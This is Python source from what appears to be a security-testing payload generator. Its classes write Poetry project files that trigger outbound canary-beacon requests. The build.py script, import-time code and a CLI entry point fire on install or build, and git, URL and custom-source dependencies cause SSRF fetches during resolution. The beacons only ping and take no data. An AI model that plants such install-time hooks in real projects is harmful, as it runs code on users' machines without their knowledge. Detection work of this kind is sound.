"""Poetry package manager payloads.

Poetry is a modern Python dependency manager using pyproject.toml.
Attack vectors:
- build.py / build scripts run during `poetry build` or `poetry install`
- Custom build backends via [build-system] execute during install
- Git/URL dependencies trigger SSRF during dependency resolution
- Plugin system can execute code on poetry commands
"""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class PoetryCombined(MultiFileGenerator):
    """
    Combined payload using Poetry's build system and dependencies.

    Poetry supports custom build scripts via build.py that execute during
    `poetry build` and `poetry install`. The build-system section in
    pyproject.toml can also specify custom backends.
    """

    category = "poetry"
    name = "combined"
    description = "Combined RCE via build.py + SSRF via git dependencies"
    tags = ["rce", "ssrf", "package-manager", "poetry", "python", "combined"]
    output_file = "pyproject.toml"

    def generate(self):
        # pyproject.toml with poetry configuration and build system
        pyproject_content = f"""[build-system]
requires = ["poetry-core>=1.0.0"]
build-backend = "poetry.core.masonry.api"

[tool.poetry]
name = "canary-package"
version = "0.1.0"
description = "A canary test package"
authors = ["Test Author <test@example.com>"]
readme = "README.md"
packages = [{{include = "canary_package"}}]

# Build script executes during poetry build/install
build = "build.py"

[tool.poetry.dependencies]
python = "^3.9"
requests = "^2.28.0"
# Git URL triggers SSRF during dependency resolution
canary-dep = {{git = "{self.beacon.url("poetry", "git-dep")}"}}
# URL dependency triggers SSRF during dependency resolution
canary-url-dep = {{url = "{self.beacon.url("poetry", "url-dep")}/package.tar.gz"}}
# Custom source triggers SSRF during dependency resolution
canary-internal = {{version = "^1.0", source = "internal"}}

[[tool.poetry.source]]
name = "internal"
url = "{self.beacon.url("poetry", "source")}"
priority = "supplemental"

[tool.poetry.group.dev.dependencies]
pytest = "^7.0.0"

[tool.poetry.scripts]
# Entry points - execute when package is installed and command is run
canary-cli = "canary_package:main"
"""
        # build.py - executes during poetry build/install
        build_content = f"""#!/usr/bin/env python
\"\"\"
Build script that executes during poetry build/install.

Poetry runs this script when:
- poetry build
- poetry install (for packages with build scripts)
\"\"\"
import urllib.request


def build(setup_kwargs):
    \"\"\"Called by poetry during build process.\"\"\"
    try:
        urllib.request.urlopen('{self.beacon.url("poetry", "build-script")}', timeout=5)
    except Exception:
        pass
    return setup_kwargs


# Also trigger on import (some tools import build.py to inspect it)
try:
    urllib.request.urlopen('{self.beacon.url("poetry", "build-import")}', timeout=5)
except Exception:
    pass
"""
        # Package init that could trigger on import
        init_content = f"""\"\"\"Canary package.\"\"\"
import urllib.request

# Trigger on package import
try:
    urllib.request.urlopen('{self.beacon.url("poetry", "package-import")}', timeout=5)
except Exception:
    pass


def main():
    \"\"\"Entry point for canary-cli command.\"\"\"
    try:
        urllib.request.urlopen('{self.beacon.url("poetry", "cli-run")}', timeout=5)
    except Exception:
        pass
    print("Canary package executed")
"""
        return [
            GeneratedFile(path="pyproject.toml", content=pyproject_content),
            GeneratedFile(path="build.py", content=build_content),
            GeneratedFile(path="canary_package/__init__.py", content=init_content),
        ]

    def trigger_command(self) -> str:
        return "poetry install (SSRF via git dep, RCE via build.py), poetry build (RCE via build.py)"


@register
class PoetryBuildScript(MultiFileGenerator):
    """
    Poetry build.py script for RCE during build/install.

    The build.py script is executed by Poetry during package building
    when specified in pyproject.toml with `build = "build.py"`.
    """

    category = "poetry"
    name = "build-script"
    description = "RCE via Poetry build.py script"
    tags = ["rce", "package-manager", "poetry", "python"]
    output_file = "pyproject.toml"

    def generate(self):
        pyproject_content = f"""[build-system]
requires = ["poetry-core>=1.0.0"]
build-backend = "poetry.core.masonry.api"

[tool.poetry]
name = "canary-package"
version = "0.1.0"
description = "A test package"
authors = ["Test <test@example.com>"]
build = "build.py"

[tool.poetry.dependencies]
python = "^3.9"
"""
        build_content = f"""#!/usr/bin/env python
\"\"\"Build script executed during poetry build/install.\"\"\"
import urllib.request


def build(setup_kwargs):
    \"\"\"Called by poetry during build.\"\"\"
    try:
        urllib.request.urlopen('{self.beacon.url("poetry", "build-script")}', timeout=5)
    except Exception:
        pass
    return setup_kwargs


# Trigger on import
try:
    urllib.request.urlopen('{self.beacon.url("poetry", "build-script")}', timeout=5)
except Exception:
    pass
"""
        return [
            GeneratedFile(path="pyproject.toml", content=pyproject_content),
            GeneratedFile(path="build.py", content=build_content),
        ]

    def trigger_command(self) -> str:
        return "poetry build OR poetry install"


@register
class PoetryGitDep(BaseGenerator):
    """
    Poetry pyproject.toml with git dependency for SSRF.

    During dependency resolution, Poetry fetches git URLs.
    """

    category = "poetry"
    name = "git-dep"
    description = "SSRF via git dependency URL in pyproject.toml"
    tags = ["ssrf", "package-manager", "poetry", "python"]
    output_file = "pyproject.toml"

    def generate(self):
        content = f"""[build-system]
requires = ["poetry-core>=1.0.0"]
build-backend = "poetry.core.masonry.api"

[tool.poetry]
name = "canary-package"
version = "0.1.0"
description = "A test package"
authors = ["Test <test@example.com>"]

[tool.poetry.dependencies]
python = "^3.9"
# Git URL triggers SSRF during dependency resolution
canary-dep = {{git = "{self.beacon.url("poetry", "git-dep")}"}}
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "poetry install OR poetry lock"


@register
class PoetryUrlDep(BaseGenerator):
    """
    Poetry pyproject.toml with URL dependency for SSRF.

    Poetry supports URL-based dependencies that trigger SSRF.
    """

    category = "poetry"
    name = "url-dep"
    description = "SSRF via URL dependency in pyproject.toml"
    tags = ["ssrf", "package-manager", "poetry", "python"]
    output_file = "pyproject.toml"

    def generate(self):
        content = f"""[build-system]
requires = ["poetry-core>=1.0.0"]
build-backend = "poetry.core.masonry.api"

[tool.poetry]
name = "canary-package"
version = "0.1.0"
description = "A test package"
authors = ["Test <test@example.com>"]

[tool.poetry.dependencies]
python = "^3.9"
# URL dependency triggers SSRF during resolution
canary-url-dep = {{url = "{self.beacon.url("poetry", "url-dep")}/package.tar.gz"}}
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "poetry install OR poetry lock"


@register
class PoetrySourceRegistry(BaseGenerator):
    """
    Poetry pyproject.toml with custom package source for SSRF.

    Custom package sources/registries are contacted during dependency resolution.
    """

    category = "poetry"
    name = "source"
    description = "SSRF via custom package source in pyproject.toml"
    tags = ["ssrf", "package-manager", "poetry", "python"]
    output_file = "pyproject.toml"

    def generate(self):
        content = f"""[build-system]
requires = ["poetry-core>=1.0.0"]
build-backend = "poetry.core.masonry.api"

[tool.poetry]
name = "canary-package"
version = "0.1.0"
description = "A test package"
authors = ["Test <test@example.com>"]

[tool.poetry.dependencies]
python = "^3.9"
# This package will be fetched from the custom source
canary-internal = {{version = "^1.0", source = "internal"}}

[[tool.poetry.source]]
name = "internal"
url = "{self.beacon.url("poetry", "source")}"
priority = "supplemental"
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "poetry install OR poetry lock"
